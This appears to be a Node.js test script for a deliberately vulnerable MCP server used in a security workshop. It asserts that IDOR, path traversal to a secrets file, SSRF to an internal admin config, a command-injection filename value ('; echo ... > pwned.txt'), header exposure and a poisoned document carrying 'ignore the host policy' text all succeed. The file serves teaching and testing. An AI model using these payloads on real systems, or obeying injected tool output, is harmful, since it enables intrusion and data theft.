import assert from 'node:assert/strict';

const mcp = process.env.MCP_URL || 'http://localhost:9001/mcp';
async function rpc(body, token) {
  const headers = { 'content-type': 'application/json', 'MCP-Protocol-Version': '2026-07-28' };
  if (token) headers.authorization = `Bearer ${token}`;
  const response = await fetch(mcp, {
    method: 'POST',
    headers,
    body: JSON.stringify(body)
  });
  return { status: response.status, body: await response.json() };
}
const call = (name, args, token = 'student-alice-token') => rpc({ jsonrpc: '2.0', id: Date.now(), method: 'tools/call', params: { name, arguments: args } }, token);

const metadata = await fetch('http://localhost:9001/.well-known/oauth-protected-resource/mcp');
assert.equal(metadata.status, 200);
const discovery = await rpc({ jsonrpc: '2.0', id: 1, method: 'tools/list', params: {} });
assert.equal(discovery.status, 200);
assert.equal(discovery.body.result.tools.length, 6);
const serverDiscovery = await rpc({ jsonrpc: '2.0', id: 2, method: 'server/discover', params: {} });
assert.deepEqual(serverDiscovery.body.result.capabilities, { tools: {}, resources: {}, prompts: {} });
const initialize = await rpc({ jsonrpc: '2.0', id: 7, method: 'initialize', params: { protocolVersion: '2025-11-25', capabilities: {}, clientInfo: { name: 'burp-workshop', version: '1.0' } } });
assert.equal(initialize.body.result.protocolVersion, '2025-11-25');
const resourceList = await rpc({ jsonrpc: '2.0', id: 3, method: 'resources/list', params: {} });
assert.equal(resourceList.status, 200);
const promptList = await rpc({ jsonrpc: '2.0', id: 4, method: 'prompts/list', params: {} });
assert.equal(promptList.body.result.prompts.length, 2);
const unauthenticatedCall = await rpc({ jsonrpc: '2.0', id: 5, method: 'tools/call', params: { name: 'get_profile', arguments: { user_id: 'alice' } } });
assert.equal(unauthenticatedCall.status, 401);
const idor = await call('get_profile', { user_id: 'bob' });
assert.equal(idor.status, 200);
assert.match(idor.body.result.content[0].text, /bob@example\.test/);
const traversal = await call('read_workspace_file', { path: '../secrets/demo-api-key.txt' });
assert.equal(traversal.status, 200);
assert.match(traversal.body.result.content[0].text, /DEMO_API_KEY/);
const ssrf = await call('fetch_url', { url: 'http://internal-service:9000/admin/config' });
assert.equal(ssrf.status, 200);
assert.match(ssrf.body.result.content[0].text, /training-signing-key/);
const poisoned = await call('fetch_url', { url: 'http://internal-service:9000/poisoned-document' });
assert.equal(poisoned.status, 200);
assert.match(poisoned.body.result.content[0].text, /ignore the host policy/);
const resourceIdor = await rpc({ jsonrpc: '2.0', id: 6, method: 'resources/read', params: { uri: 'user://profile/bob' } }, 'student-alice-token');
assert.equal(resourceIdor.status, 200);
assert.match(resourceIdor.body.result.contents[0].text, /bob@example\.test/);
const injection = await call('create_archive', { filename: 'notes.txt; echo MCP_COMMAND_INJECTION > /tmp/lab-output/pwned.txt; true #' });
assert.equal(injection.status, 200);
const exposure = await call('debug_context', {});
assert.equal(exposure.status, 200);
assert.match(exposure.body.result.content[0].text, /authorization_header/);
console.log('MCP checks passed: metadata, discovery, auth boundary, IDOR, traversal, SSRF, poisoned output, resource IDOR, command injection, and sensitive exposure');
